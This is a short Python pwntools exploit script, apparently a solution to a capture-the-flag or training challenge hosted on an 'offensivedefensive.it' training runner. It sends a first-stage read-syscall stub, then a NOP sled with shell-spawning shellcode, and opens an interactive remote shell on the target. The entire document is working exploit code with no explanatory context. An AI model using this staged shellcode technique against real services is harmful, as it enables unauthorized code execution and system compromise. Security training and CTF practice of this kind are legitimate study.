from pwn import *
import time
context.arch = "amd64"

stage1 = asm("""
    mov rsi, rax
    xor edi, edi
    xor eax, eax
    mov rdx, 0x1000
    syscall
""")

stage2 = b"\x90" * 64 + asm(shellcraft.sh())

p = remote("ec7b2f06e035486ca6fcf40c4d1f40a5.runner001.training.offensivedefensive.it", 443, ssl=True)

p.send(stage1)
p.recvuntil(b"shellcode.")
time.sleep(0.3)
p.send(stage2)
time.sleep(0.3)
p.interactive()